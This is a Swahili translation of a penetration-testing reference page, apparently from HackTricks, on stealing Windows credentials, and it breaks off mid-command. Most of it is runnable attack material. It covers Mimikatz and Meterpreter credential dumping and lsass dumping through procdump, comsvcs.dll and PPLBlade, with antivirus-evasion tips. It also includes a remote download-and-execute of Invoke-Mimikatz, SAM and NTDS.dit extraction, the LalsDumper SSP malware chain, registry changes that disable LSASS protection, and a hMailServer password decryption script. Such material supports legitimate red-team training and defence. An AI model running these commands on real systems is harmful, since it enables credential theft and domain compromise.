# <span class="translation-source-anchor" id="stealing-windows-credentials"></span>Kuiba Vitambulisho vya Windows

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="credentials-mimikatz"></span>Vitambulisho vya Mimikatz

```bash
#Elevate Privileges to extract the credentials
privilege::debug #This should give am error if you are Admin, butif it does, check if the SeDebugPrivilege was removed from Admins
token::elevate
#Extract from lsass (memory)
sekurlsa::logonpasswords
#Extract from lsass (service)
lsadump::lsa /inject
#Extract from SAM
lsadump::sam
#One liner
mimikatz "privilege::debug" "token::elevate" "sekurlsa::logonpasswords" "lsadump::lsa /inject" "lsadump::sam" "lsadump::cache" "sekurlsa::ekeys" "exit"
```

**Tafuta mambo mengine ambayo Mimikatz inaweza kufanya katika** [**ukurasa huu**](credentials-mimikatz.md).

### Invoke-Mimikatz

```bash
IEX (New-Object System.Net.Webclient).DownloadString('https://raw.githubusercontent.com/clymb3r/PowerShell/master/Invoke-Mimikatz/Invoke-Mimikatz.ps1')
Invoke-Mimikatz -DumpCreds #Dump creds from memory
Invoke-Mimikatz -Command '"privilege::debug" "token::elevate" "sekurlsa::logonpasswords" "lsadump::lsa /inject" "lsadump::sam" "lsadump::cache" "sekurlsa::ekeys" "exit"'
```

[**Jifunze kuhusu baadhi ya hatua zinazoweza kulinda vitambulisho hapa.**](credentials-protections.md) **Hatua hizi za ulinzi zinaweza kuzuia Mimikatz kutoa baadhi ya vitambulisho.**

## <span class="translation-source-anchor" id="credentials-with-meterpreter"></span>Vitambulisho ukitumia Meterpreter

Tumia [**Programu-jalizi ya Vitambulisho**](https://github.com/carlospolop/MSF-Credentials) **ambayo** nimeunda ili **kutafuta manenosiri na heshi** kwenye kifaa cha mwathiriwa.

```bash
#Credentials from SAM
post/windows/gather/smart_hashdump
hashdump

#Using kiwi module
load kiwi
creds_all
kiwi_cmd "privilege::debug" "token::elevate" "sekurlsa::logonpasswords" "lsadump::lsa /inject" "lsadump::sam"

#Using Mimikatz module
load mimikatz
mimikatz_command -f "sekurlsa::logonpasswords"
mimikatz_command -f "lsadump::lsa /inject"
mimikatz_command -f "lsadump::sam"
```

## <span class="translation-source-anchor" id="bypassing-av"></span>Kukwepa AV

### Procdump + Mimikatz

Kwa kuwa **Procdump kutoka** [**SysInternals** ](https://docs.microsoft.com/en-us/sysinternals/downloads/sysinternals-suite)**ni zana halali ya Microsoft**, Defender haiitambui.\
Unaweza kutumia zana hii **kutupa maudhui ya mchakato wa lsass**, **kupakua faili la dump** na **kutoa** **vitambulisho ndani ya kifaa** kutoka kwenye faili hilo.

Unaweza pia kutumia [SharpDump](https://github.com/GhostPack/SharpDump).

```bash:Dump lsass
#Local
C:\procdump.exe -accepteula -ma lsass.exe lsass.dmp
#Remote, mount https://live.sysinternals.com which contains procdump.exe
net use Z: https://live.sysinternals.com
Z:\procdump.exe -accepteula -ma lsass.exe lsass.dmp
# Get it from webdav
\\live.sysinternals.com\tools\procdump.exe -accepteula -ma lsass.exe lsass.dmp
```

```c:Extract credentials from the dump
//Load the dump
mimikatz # sekurlsa::minidump lsass.dmp
//Extract credentials
mimikatz # sekurlsa::logonPasswords
```

Mchakato huu hufanywa kiotomatiki kwa kutumia [SprayKatz](https://github.com/aas-n/spraykatz): `./spraykatz.py -u H4x0r -p L0c4L4dm1n -t 192.168.1.0/24`

**Tanbihi**: Baadhi ya **AV** zinaweza **kutambua** matumizi ya **procdump.exe kutupa maudhui ya lsass.exe** kuwa **ni hasidi** , sababu ni kwamba **zinatambua** mfuatano wa herufi **"procdump.exe" na "lsass.exe"**. Kwa hiyo ni **vigumu zaidi kutambuliwa** **kupitisha** **kama hoja** **PID** ya lsass.exe kwa procdump **badala ya** **jina lsass.exe.**

### <span class="translation-source-anchor" id="dumping-lsass-with-comsvcsdll"></span>Kutupa maudhui ya lsass kwa kutumia **comsvcs.dll**

DLL inayoitwa **comsvcs.dll** inayopatikana katika `C:\Windows\System32` inahusika na **kutupa maudhui ya kumbukumbu ya mchakato** iwapo mfumo utaharibika. DLL hii ina **chaguo la kukokotoa** linaloitwa **`MiniDumpW`**, lililoundwa ili kuitwa kwa kutumia `rundll32.exe`.\
Hoja mbili za kwanza si muhimu, lakini ya tatu imegawanywa katika vipengele vitatu. Kitambulisho cha mchakato ambao maudhui yake yatatupwa ni kipengele cha kwanza, eneo la faili la dump ni la pili, na kipengele cha tatu lazima kiwe neno **full**. Hakuna chaguo mbadala.\
Baada ya kuchanganua vipengele hivi vitatu, DLL huunda faili la dump na kuhamisha kumbukumbu ya mchakato uliobainishwa hadi kwenye faili hilo.\
Inawezekana kutumia **comsvcs.dll** kutupa maudhui ya mchakato wa lsass, hivyo kuondoa hitaji la kupakia na kutekeleza procdump. Mbinu hii imeelezwa kwa kina katika [https://en.hackndo.com/remote-lsass-dump-passwords/](https://en.hackndo.com/remote-lsass-dump-passwords).<sup>[[9]](#references)</sup>

Amri ifuatayo hutumika kuitekeleza:

```bash
rundll32.exe C:\Windows\System32\comsvcs.dll MiniDump <lsass pid> lsass.dmp full
```

**Unaweza kugeuza mchakato huu kiotomatiki kwa kutumia** [**lssasy**](https://github.com/Hackndo/lsassy).

**Utekelezaji unaotegemea nambari ya ordinal:** `rundll32.exe` inaweza kuita export ileile ya `comsvcs.dll` kwa kutumia `#+000024` badala ya kutaja `MiniDump`. Katika kisa kilichoripotiwa, `tasklist` na `find` zilitambua PID ya LSASS. Hili hubadilisha mstari wa amri, si ruhusa zinazohitajika ili kutupa kumbukumbu ya LSASS. Faili ya matokeo si lazima iwe na kiendelezi cha `.dmp`.<sup>[[19]](#references)</sup>

```cmd
rundll32.exe C:\Windows\System32\comsvcs.dll,#+000024 <lsass_pid> C:\Windows\Temp\lsass.dmp full
```

### <span class="translation-source-anchor" id="dumping-lsass-with-task-manager"></span>**Kutupa kumbukumbu ya lsass kwa kutumia Task Manager**

1. Bofya kulia kwenye Upau wa Kazi, kisha ubofye Task Manager
2. Bofya More details
3. Tafuta mchakato wa "Local Security Authority Process" katika kichupo cha Processes
4. Bofya kulia kwenye mchakato wa "Local Security Authority Process", kisha ubofye "Create dump file".

### <span class="translation-source-anchor" id="dumping-lsass-with-procdump"></span>Kutupa kumbukumbu ya lsass kwa kutumia procdump

[Procdump](https://docs.microsoft.com/en-us/sysinternals/downloads/procdump) ni programu ya mfumo iliyotiwa saini na Microsoft, iliyo sehemu ya mkusanyiko wa zana za [sysinternals](https://docs.microsoft.com/en-us/sysinternals/).

Dampo la ajali la mfumo mzima lililokuwepo awali, au nakala iliyobanwa katika folda ya mtumiaji inayoweza kufikiwa, huenda likahifadhi taarifa za vitambulisho kwa ajili ya uchanganuzi wa nje ya mtandao. Majina ya faili kama `MEMORY.DMP` na `MEMORY.7z` ni vidokezo vya kuanzisha ukaguzi tu: thibitisha asili na ufikiaji wake, na usidhani kuwa yana vitambulisho vinavyoweza kutumiwa au ambavyo bado ni halali.

```
Get-Process -Name LSASS
.\procdump.exe -ma 608 lsass.dmp
```

## <span class="translation-source-anchor" id="offline-credential-extraction-from-vm-snapshots"></span>Uchimbuaji wa vitambulisho nje ya mtandao kutoka kwenye vijipicha vya VM

Nakala rudufu ya VM inayoweza kusomeka inaweza kuwa na **picha ya kumbukumbu ya mashine mgeni** iliyohifadhiwa, hata bila kufikia mashine mgeni inayoendesha au LSASS. Kwa VMware, tambua metadata ya kijipicha cha `.vmsn` na faili yake shirikishi ya `.vmem` inapokuwepo; usichanganye mojawapo na picha ya diski ya `.vmdk`. `VMkatz` huchanganua vijipicha au ingizo la saraka ya VM na inaweza kurejesha [vitambulisho vya vipindi vya kuingia vya Windows](credentials-mimikatz.md), kama vile heshi na tiketi, kutoka kwenye kumbukumbu ya mashine mgeni. Pia inaweza kukagua diski pepe ili kutafuta taarifa za SAM/LSA. Sharti ni kuwa na ufikiaji wa faili za nakala rudufu, si haki za utatuzi kwenye VM inayotumika.<sup>[[17]](#references)[[18]](#references)</sup>

```bash
vmkatz snapshot.vmsn
vmkatz --disk disk.vmdk snapshot.vmsn   # Resolve paged-out data when a disk is available
vmkatz /path/to/vm-directory/          # Discover supported VM files
```

Mfano katika Checkpoint ulirejesha heshi ya NT ya Msimamizi wa **ndani** kutoka kwenye kijipicha cha VM inayojitegemea. Iliweza tu kuthibitisha utambulisho kwenye kikoa baada ya kuthibitisha kando kuwa nenosiri lilikuwa limetumika tena; heshi ya ndani kutoka kwenye nakala rudufu si kitambulisho cha kikoa moja kwa moja. Kwenye seva pangishi yenye kumbukumbu ndogo, VMkatz inaweza kuchanganua na kuachilia kurasa kwa hatua, lakini kunakili kijipicha kwenye seva pangishi kubwa zaidi kwa ajili ya uchanganuzi kunaweza bado kuwa chaguo bora.<sup>[[17]](#references)[[18]](#references)</sup>

## <span class="translation-source-anchor" id="dumpin-lsass-with-pplblade"></span>Kutupa kumbukumbu ya lsass kwa kutumia PPLBlade

[**PPLBlade**](https://github.com/tastypepperoni/PPLBlade) ni zana ya kutupa kumbukumbu ya mchakato uliolindwa inayosaidia kuficha faili la dampo la kumbukumbu na kulihamisha kwenye vituo vya mbali bila kulihifadhi kwenye diski.

**Utendaji muhimu**:

1. Kukwepa ulinzi wa PPL
2. Kuficha faili za dampo la kumbukumbu ili kukwepa mbinu za Defender za kutambua vitisho kwa kutumia saini
3. Kupakia dampu ya kumbukumbu kwa kutumia mbinu za upakiaji za RAW na SMB bila kuihifadhi kwenye diski (dampu isiyo na faili)

```bash
PPLBlade.exe --mode dump --name lsass.exe --handle procexp --obfuscate --dumpmode network --network raw --ip 192.168.1.17 --port 1234
```

## <span class="translation-source-anchor" id="lalsdumper--ssp-based-lsass-dumping-without-minidumpwritedump"></span>LalsDumper – Kudumpu LSASS kwa kutumia SSP bila MiniDumpWriteDump

Ink Dragon hutumia dumper ya hatua tatu inayoitwa **LalsDumper** , ambayo haiiti kamwe `MiniDumpWriteDump`, kwa hivyo ndoano za EDR kwenye API hiyo hazichochewi:<sup>[[3]](#references)</sup>

1. **Kipakiaji cha hatua ya 1 (`lals.exe`)** – hutafuta ndani ya `fdp.dll` kishikilia nafasi chenye herufi 32 ndogo za `d`, hukibadilisha na njia kamili ya `rtu.txt`, huhifadhi DLL iliyorekebishwa kama `nfdp.dll`, kisha huita `AddSecurityPackageA("nfdp","fdp")`. Hili hulazimisha **LSASS** kupakia DLL hasidi kama Mtoa Usaidizi wa Usalama (SSP) mpya.
2. **Hatua ya 2 ndani ya LSASS** – LSASS inapopakia `nfdp.dll`, DLL husoma `rtu.txt`, hufanya XOR kwa kila baiti kwa kutumia `0x20`, na kuweka blob iliyosimbuliwa kwenye kumbukumbu kabla ya kuhamisha utekelezaji.
3. **Dumper ya hatua ya 3** – payload iliyowekwa kwenye kumbukumbu hutekeleza upya mantiki ya MiniDump kwa kutumia **syscall za moja kwa moja** zinazotatuliwa kutoka kwa majina ya API yaliyohashishwa (`seed = 0xCD7815D6; h ^= (ch + ror32(h,8))`). Uhamishaji maalum unaoitwa `Tom` hufungua `%TEMP%\<pid>.ddt`, hutiririsha dampu ya LSASS iliyobanwa hadi kwenye faili, na hufunga kishikio ili uhamishaji wa data nje uweze kufanyika baadaye.

Maelezo kwa waendeshaji:

* Weka `lals.exe`, `fdp.dll`, `nfdp.dll`, na `rtu.txt` kwenye saraka moja. Hatua ya 1 hubadilisha kishikilia nafasi kilichowekwa moja kwa moja kwenye msimbo na njia kamili ya `rtu.txt`, kwa hivyo kuvitenganisha huvunja mnyororo.
* Usajili hufanyika kwa kuongeza `nfdp` kwenye `HKLM\SYSTEM\CurrentControlSet\Control\Lsa\Security Packages`. Unaweza kuweka thamani hiyo mwenyewe ili kuifanya LSASS ipakie upya SSP kila inapowashwa.
* Faili za `%TEMP%\*.ddt` ni dampu zilizobanwa. Zifungue kwa programu ya kubanua faili ndani ya kifaa, kisha uzitumie kwenye Mimikatz/Volatility ili kutoa vitambulisho.
* Kuendesha `lals.exe` kunahitaji haki za admin/SeTcb ili `AddSecurityPackageA` ifanikiwe; simu hiyo inaporudi, LSASS hupakia SSP tapeli na kutekeleza Hatua ya 2 bila kuonyesha chochote.
* Kuondoa DLL kwenye diski hakuiondoi kutoka LSASS. Futa ingizo la sajili na uwashe upya LSASS (washa upya kompyuta), au iache kwa ajili ya uendelevu wa muda mrefu.

## CrackMapExec

### <span class="translation-source-anchor" id="dump-sam-hashes"></span>Dampu heshi za SAM

```
cme smb 192.168.1.0/24 -u UserNAme -p 'PASSWORDHERE' --sam
```

### <span class="translation-source-anchor" id="dump-lsa-secrets"></span>Dampu siri za LSA

```
cme smb 192.168.1.0/24 -u UserNAme -p 'PASSWORDHERE' --lsa
```

### <span class="translation-source-anchor" id="dump-the-ntdsdit-from-target-dc"></span>Dampu NTDS.dit kutoka kwa DC lengwa

```
cme smb 192.168.1.100 -u UserNAme -p 'PASSWORDHERE' --ntds
#~ cme smb 192.168.1.100 -u UserNAme -p 'PASSWORDHERE' --ntds vss
```

### <span class="translation-source-anchor" id="dump-the-ntdsdit-password-history-from-target-dc"></span>Dampu historia ya nywila za NTDS.dit kutoka kwa DC lengwa

```
#~ cme smb 192.168.1.0/24 -u UserNAme -p 'PASSWORDHERE' --ntds-history
```

### <span class="translation-source-anchor" id="show-the-pwdlastset-attribute-for-each-ntdsdit-account"></span>Onyesha sifa ya pwdLastSet kwa kila akaunti ya NTDS.dit

```
#~ cme smb 192.168.1.0/24 -u UserNAme -p 'PASSWORDHERE' --ntds-pwdLastSet
```

## <span class="translation-source-anchor" id="stealing-sam--system"></span>Kuiba SAM na SYSTEM

Faili hizi zinapaswa **kuwekwa** kwenye _C:\windows\system32\config\SAM_ na _C:\windows\system32\config\SYSTEM._ Lakini **huwezi kuzinakili tu kwa njia ya kawaida** kwa sababu zimelindwa.

### <span class="translation-source-anchor" id="from-registry"></span>Kutoka kwenye Sajili

Njia rahisi zaidi ya kuiba faili hizo ni kupata nakala kutoka kwenye sajili:

```
reg save HKLM\sam sam
reg save HKLM\system system
reg save HKLM\security security
```

**Pakua** faili hizo kwenye mashine yako ya Kali na **utoe heshi** kwa kutumia:

```
samdump2 SYSTEM SAM
impacket-secretsdump -sam sam -security security -system system LOCAL
```

### <span class="translation-source-anchor" id="volume-shadow-copy"></span>Skuggkopia av volym

Unaweza kutumia huduma hii kunakili faili zilizolindwa. Unahitaji kuwa Msimamizi.

Kwa mtiririko tofauti wa kazi unaotumia picha za awali zilizofichuliwa tayari kwenye hifadhi ya mtandao inayosomeka, tazama [Matoleo ya Awali ya SMB](../../network-services-pentesting/pentesting-smb/#read-previous-versions-exposed-by-a-share).

#### <span class="translation-source-anchor" id="using-vssadmin"></span>Kutumia vssadmin

Programu ya vssadmin inapatikana tu katika matoleo ya Windows Server

```bash
vssadmin create shadow /for=C:
#Copy SAM
copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy8\windows\system32\config\SAM C:\Extracted\SAM
#Copy SYSTEM
copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy8\windows\system32\config\SYSTEM C:\Extracted\SYSTEM
#Copy ntds.dit
copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy8\windows\ntds\ntds.dit C:\Extracted\ntds.dit

# You can also create a symlink to the shadow copy and access it
mklink /d c:\shadowcopy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy1\
```

Lakini unaweza kufanya vivyo hivyo kupitia **Powershell**. Huu ni mfano wa **jinsi ya kunakili faili ya SAM** (diski kuu inayotumika ni "C:" na imehifadhiwa kwenye C:\users\Public) lakini unaweza kutumia njia hii kunakili faili yoyote iliyolindwa:

```bash
$service=(Get-Service -name VSS)
if($service.Status -ne "Running"){$notrunning=1;$service.Start()}
$id=(gwmi -list win32_shadowcopy).Create("C:\","ClientAccessible").ShadowID
$volume=(gwmi win32_shadowcopy -filter "ID='$id'")
cmd /c copy "$($volume.DeviceObject)\windows\system32\config\sam" C:\Users\Public
cmd /c copy "$($volume.DeviceObject)\windows\system32\config\system" C:\Users\Public
cmd /c copy "$($volume.DeviceObject)\windows\ntds\ntds.dit" C:\Users\Public
$volume.Delete();if($notrunning -eq 1){$service.Stop()}
```

Msimbo kutoka kwenye kitabu: [https://0xword.com/es/libros/99-hacking-windows-ataques-a-sistemas-y-redes-microsoft.html](https://0xword.com/es/libros/99-hacking-windows-ataques-a-sistemas-y-redes-microsoft.html)<sup>[[7]](#references)</sup>

### Invoke-NinjaCopy

Hatimaye, unaweza pia kutumia [**hati ya PowerShell Invoke-NinjaCopy**](https://github.com/PowerShellMafia/PowerSploit/blob/master/Exfiltration/Invoke-NinjaCopy.ps1) kutengeneza nakala ya SAM, SYSTEM na ntds.dit.

```bash
Invoke-NinjaCopy.ps1 -Path "C:\Windows\System32\config\sam" -LocalDestination "c:\copy_of_local_sam"
```

## <span class="translation-source-anchor" id="active-directory-credentials---ntdsdit"></span>**Vitambulisho vya Active Directory - NTDS.dit**

Faili ya **NTDS.dit** inajulikana kama kiini cha **Active Directory**, na huhifadhi data muhimu kuhusu vitu vya watumiaji, vikundi na uanachama wao. Hapo ndipo **heshi za nywila** za watumiaji wa kikoa huhifadhiwa. Faili hii ni hifadhidata ya **Injini ya Hifadhi Inayoweza Kupanuliwa (ESE)** na iko kwenye **_%SystemRoom%/NTDS/ntds.dit_**.

Katika hifadhidata hii, majedwali matatu makuu huhifadhiwa:

- **Jedwali la Data**: Jedwali hili huhifadhi maelezo kuhusu vitu kama watumiaji na vikundi.
- **Jedwali la Viungo**: Hufuatilia mahusiano, kama vile uanachama wa vikundi.
- **Jedwali la SD**: **Vifafanuzi vya usalama** vya kila kitu huhifadhiwa hapa, na kuhakikisha usalama na udhibiti wa ufikiaji wa vitu vilivyohifadhiwa.

Utafiti wa Christoffer Andersson kuhusu tabaka la hifadhidata unaeleza majedwali haya na tabia zake zinazotegemea toleo kwa undani zaidi.<sup>[[8]](#references)</sup>

Windows hutumia _Ntdsa.dll_ kuingiliana na faili hiyo, na hutumiwa na _lsass.exe_. Kisha, **sehemu** ya faili ya **NTDS.dit** inaweza kupatikana **ndani ya kumbukumbu ya `lsass`** (huenda unaweza kupata data iliyofikiwa hivi majuzi zaidi kutokana na maboresho ya utendaji yanayotokana na kutumia **akiba**).

#### <span class="translation-source-anchor" id="decrypting-the-hashes-inside-ntdsdit"></span>Kufungua usimbaji wa heshi zilizo ndani ya NTDS.dit

Heshi husimbwa mara tatu:

1. Fungua usimbaji wa Ufunguo wa Usimbaji wa Nywila (**PEK**) kwa kutumia **BOOTKEY** na **RC4**.
2. Fungua **hash** kwa kutumia **PEK** na **RC4**.
3. Fungua **hash** kwa kutumia **DES**.

**PEK** ina **thamani sawa kwenye kila kidhibiti cha kikoa**, lakini **imesimbwa kwa njia fiche** ndani ya **NTDS.dit** kwa kutumia **BOOTKEY** ya kipekee ya kidhibiti hicho cha kikoa kutoka kwenye hive ya **SYSTEM** . Kwa hiyo, ili kutoa vitambulisho unahitaji **NTDS.dit** na **SYSTEM** (`C:\Windows\System32\config\SYSTEM`).

Mbinu tofauti ya [kuelekeza upya jedwali la vipini vya kernel](../../binary-exploitation/windows-kernel-exploitation/file-handle-table-object-redirection.md) inaweza kunakili object ya faili ya NTDS ambayo tayari imefunguliwa bila VSS, lakini inahitaji primitive ya kusoma/kuandika kernel kiholela kwenye kidhibiti cha kikoa.<sup>[[16]](#references)</sup>

### <span class="translation-source-anchor" id="copying-ntdsdit-using-ntdsutil"></span>Kunakili NTDS.dit kwa kutumia Ntdsutil

Inapatikana tangu Windows Server 2008.

```bash
ntdsutil "ac i ntds" "ifm" "create full c:\copy-ntds" quit quit
```

Unaweza pia kutumia hila ya [**nakala ya kivuli cha ujazo**](#stealing-sam-and-system) kunakili faili ya **ntds.dit** . Kumbuka kwamba utahitaji pia nakala ya **faili ya SYSTEM** (tena, [**itoa kutoka kwenye sajili au utumie hila ya nakala ya kivuli cha ujazo**](#stealing-sam-and-system)).

### <span class="translation-source-anchor" id="extracting-hashes-from-ntdsdit"></span>**Kutoa hash kutoka kwa NTDS.dit**

Baada ya **kupata** faili za **NTDS.dit** na **SYSTEM** , unaweza kutumia zana kama _secretsdump.py_ **kutoa hash**:

```bash
secretsdump.py LOCAL -ntds ntds.dit -system SYSTEM -outputfile credentials.txt
```

Unaweza pia **kuzitoa kiotomatiki** kwa kutumia akaunti halali ya msimamizi wa kikoa:

```
secretsdump.py -just-dc-ntlm <DOMAIN>/<USER>@<DOMAIN_CONTROLLER>
```

Kwa **faili kubwa za NTDS.dit** , inapendekezwa kuzitoa kwa kutumia [gosecretsdump](https://github.com/c-sto/gosecretsdump).

Hatimaye, unaweza pia kutumia **moduli ya metasploit**: _post/windows/gather/credentials/domain_hashdump_ au **mimikatz** `lsadump::lsa /inject`

### <span class="translation-source-anchor" id="extracting-domain-objects-from-ntdsdit-to-an-sqlite-database"></span>**Kutoa object za kikoa kutoka NTDS.dit hadi kwenye hifadhidata ya SQLite**

Object za NTDS zinaweza kutolewa hadi kwenye hifadhidata ya SQLite kwa kutumia [ntdsdotsqlite](https://github.com/almandin/ntdsdotsqlite). Si siri pekee zinazotolewa, bali pia object nzima na sifa zake ili kupata maelezo zaidi baada ya faili ghafi ya NTDS.dit kurejeshwa.

```
ntdsdotsqlite ntds.dit -o ntds.sqlite --system SYSTEM.hive
```

Hive ya `SYSTEM` ni ya hiari, lakini huruhusu usimbuaji wa siri (hash za NT na LM, vitambulisho vya ziada kama vile nywila za maandishi wazi, funguo za Kerberos au trust, na historia za nywila za NT na LM). Pamoja na maelezo mengine, data ifuatayo hutolewa: akaunti za watumiaji na mashine pamoja na hash zake, alama za UAC, mihuri ya muda ya kuingia na kubadilisha nywila mara ya mwisho, maelezo ya akaunti, majina, UPN, SPN, vikundi na uanachama wa kujirudia, mti wa vitengo vya shirika na uanachama wake, vikoa vinavyoaminika pamoja na aina, mwelekeo na sifa za uaminifu...

## Lazagne

Pakua faili la binary kutoka [hapa](https://github.com/AlessandroZ/LaZagne/releases). unaweza kutumia faili hili la binary kutoa vitambulisho kutoka kwenye programu mbalimbali.

```
lazagne.exe all
```

## <span class="translation-source-anchor" id="other-tools-for-extracting-credentials-from-sam-and-lsass"></span>Zana nyingine za kutoa vitambulisho kutoka SAM na LSASS

### <span class="translation-source-anchor" id="windows-credentials-editor-wce"></span>Kihariri cha Vitambulisho vya Windows (WCE)

Zana hii inaweza kutumika kutoa vitambulisho vya kuingia kutoka kwenye kumbukumbu. Pakua kutoka hapa: [http://www.ampliasecurity.com/research/windows-credentials-editor/](https://www.ampliasecurity.com/research/windows-credentials-editor/)

### fgdump

Toa vitambulisho vya kuingia kutoka kwenye faili ya SAM

```
You can find this binary inside Kali, just do: locate fgdump.exe
fgdump.exe
```

### PwDump

Toa vitambulisho vya kuingia kutoka kwenye faili ya SAM

```
You can find this binary inside Kali, just do: locate pwdump.exe
PwDump.exe -o outpwdump -x 127.0.0.1
type outpwdump
```

### PwDump7

Pakua kutoka hapa:[ http://www.tarasco.org/security/pwdump_7](http://www.tarasco.org/security/pwdump_7) kisha **itekeleze** tu na nywila zitatolewa.

## <span class="translation-source-anchor" id="mining-idle-rdp-sessions-and-weakening-security-controls"></span>Kuchunguza vipindi vya RDP visivyotumika na kudhoofisha vidhibiti vya usalama

RAT ya FinalDraft ya Ink Dragon inajumuisha kazi ya `DumpRDPHistory` ambayo mbinu zake zinafaa kwa mjaribu yeyote wa timu nyekundu:<sup>[[3]](#references)</sup>

### <span class="translation-source-anchor" id="dumprdphistory-style-telemetry-collection"></span>Ukusanyaji wa telemetria kwa mtindo wa DumpRDPHistory

* **Malengo ya RDP yanayotoka** – changanua kila hive ya mtumiaji kwenye `HKU\<SID>\SOFTWARE\Microsoft\Terminal Server Client\Servers\*`. Kila subkey huhifadhi jina la seva, `UsernameHint`, na muhuri wa muda wa uandishi wa mwisho. Unaweza kuiga mantiki ya FinalDraft kwa kutumia PowerShell:

  ```powershell
  Get-ChildItem HKU:\ | Where-Object { $_.Name -match "S-1-5-21" } | ForEach-Object {
      Get-ChildItem "${_.Name}\SOFTWARE\Microsoft\Terminal Server Client\Servers" -ErrorAction SilentlyContinue |
        ForEach-Object {
            $server = Split-Path $_.Name -Leaf
            $user = (Get-ItemProperty $_.Name).UsernameHint
            "OUT:$server:$user:$((Get-Item $_.Name).LastWriteTime)"
        }
  }
  ```

* **Ushahidi wa RDP inayoingia** – uliza kumbukumbu ya `Microsoft-Windows-TerminalServices-LocalSessionManager/Operational` kwa Vitambulisho vya Tukio **21** (kuingia kumefaulu) na **25** (kukatika kwa muunganisho) ili kubaini ni nani aliyesimamia kompyuta:

  ```powershell
  Get-WinEvent -LogName "Microsoft-Windows-TerminalServices-LocalSessionManager/Operational" \
    | Where-Object { $_.Id -in 21,25 } \
    | Select-Object TimeCreated,@{n='User';e={$_.Properties[1].Value}},@{n='IP';e={$_.Properties[2].Value}}
  ```

Ukishajua ni Msimamizi wa Kikoa yupi anayeunganika mara kwa mara, tupa LSASS (kwa LalsDumper/Mimikatz) wakati kipindi chake **kilichokatishwa muunganisho** bado kipo. Njia mbadala ya CredSSP + NTLM huacha kithibitishaji na tokeni zake kwenye LSASS, ambazo zinaweza kutumiwa tena kupitia SMB/WinRM ili kupata `NTDS.dit` au kuweka njia ya kudumu kwenye vidhibiti vya kikoa.

### <span class="translation-source-anchor" id="registry-downgrades-targeted-by-finaldraft"></span>Mabadiliko ya sajili yaliyolengwa na FinalDraft

Programu hasidi hiyo hiyo pia hubadilisha vitufe kadhaa vya sajili ili kurahisisha wizi wa vitambulisho vya kuingia:<sup>[[3]](#references)</sup>

```cmd
reg add HKLM\SYSTEM\CurrentControlSet\Control\Lsa /v DisableRestrictedAdmin /t REG_DWORD /d 1 /f
reg add HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System /v LocalAccountTokenFilterPolicy /t REG_DWORD /d 1 /f
reg add HKLM\SYSTEM\CurrentControlSet\Control\Lsa /v DSRMAdminLogonBehavior /t REG_DWORD /d 2 /f
reg add HKLM\SYSTEM\CurrentControlSet\Control\Lsa /v RunAsPPL /t REG_DWORD /d 0 /f
```

* `DisableRestrictedAdmin=1` huzima Restricted Admin kwa RDP inayoingia; **haiwashi** uhamishaji wa heshi kupitia hali hiyo. Kuweka thamani kuwa `0` huruhusu Restricted Admin kwenye lengwa, lakini mteja lazima aombe `/RestrictedAdmin` au atumie sera inayohitaji Restricted Admin.<sup>[[14]](#references)</sup> Heshi pekee haitoi haki za msimamizi wa mbali; tazama [masharti ya awali ya uthibitishaji wa RDP](../../network-services-pentesting/pentesting-rdp.md).<sup>[[15]](#references)</sup>
* `LocalAccountTokenFilterPolicy=1` huzima uchujaji wa tokeni za UAC ili wasimamizi wa ndani wapate tokeni zisizo na vikwazo kupitia mtandao.
* `DSRMAdminLogonBehavior=2` humruhusu msimamizi wa DSRM kuingia wakati DC iko mtandaoni, na kuwapa washambuliaji akaunti nyingine iliyojengewa ndani yenye mamlaka ya juu.
* `RunAsPPL=0` huondoa ulinzi wa LSASS PPL, na kufanya ufikiaji wa kumbukumbu kuwa rahisi sana kwa zana za kutupa kumbukumbu kama LalsDumper.

## <span class="translation-source-anchor" id="hmailserver-configuration-credentials-post-compromise"></span>Vitambulisho vya kuingia vya usanidi wa hMailServer (baada ya kuathiriwa kwa mfumo)

Kagua faili halisi za usanidi `C:\Program Files\hMailServer\Bin\hMailServer.ini`, `C:\Program Files (x86)\hMailServer\Bin\hMailServer.ini`, na `C:\ProgramData\hMailServer\hMailServer.ini` kulingana na mpangilio wa usakinishaji. Thamani ya `[Security] AdministratorPassword=` inayosomeka na isiyo tupu ni heshi ya nenosiri la msimamizi wa hMailServer; si ushahidi wa nenosiri la Msimamizi wa Windows. Ikiwa nenosiri hilo litapatikana, kutumia akaunti ya Windows kunahitaji kuthibitisha kivyake kwamba nenosiri limetumika tena na kwamba akaunti ina haki za kuingia.

Kwa usakinishaji unaotumia hifadhidata ya SQL CE, thamani tofauti ya `[Database] Password=` katika INI hulinda hifadhidata. Katika usakinishaji wa zamani, thamani hii husimbwa kwa Blowfish kwa kutumia ufunguo tuli `THIS_KEY_IS_NOT_SECRET` na ubadilishaji wa mpangilio wa biti katika maneno ya baiti 4. Tumia mfuatano wa heksadesimali kutoka kwenye INI pamoja na kijisehemu hiki cha Python:<sup>[[2]](#references)</sup>

Kwanza thibitisha kwamba akaunti ya sasa inaweza kusoma **faili zote mbili** , INI na hifadhidata inayolingana ya SQL CE `.sdf`. Nenosiri la INI hulinda hifadhidata; ni tofauti na heshi za akaunti za kisanduku cha barua zilizohifadhiwa ndani yake. Kagua au pandisha toleo la **nakala** ya hifadhidata inayotumika, kamwe si faili inayotumika moja kwa moja.

```python
from Crypto.Cipher import Blowfish
import binascii

def swap4(data):
    return b"".join(data[i:i+4][::-1] for i in range(0, len(data), 4))
enc_hex = "HEX_FROM_HMAILSERVER_INI"
enc = binascii.unhexlify(enc_hex)
key = b"THIS_KEY_IS_NOT_SECRET"
plain = swap4(Blowfish.new(key, Blowfish.MODE_ECB).decrypt(swap4(enc))).rstrip(b"\x00")
print(plain.decode())
```

Ukiwa na nenosiri lililo wazi, nakili hifadhidata ya SQL CE ili kuepuka kufungwa kwa faili, pakia kiendeshi cha biti 32, na uipandishe toleo ikihitajika kabla ya kuuliza heshi:

```powershell
Copy-Item "C:\Program Files (x86)\hMailServer\Database\hMailServer.sdf" C:\Windows\Temp\
Add-Type -Path "C:\Program Files (x86)\Microsoft SQL Server Compact Edition\v4.0\Desktop\System.Data.SqlServerCe.dll"
$engine = New-Object System.Data.SqlServerCe.SqlCeEngine("Data Source=C:\Windows\Temp\hMailServer.sdf;Password=[DBPASS]")
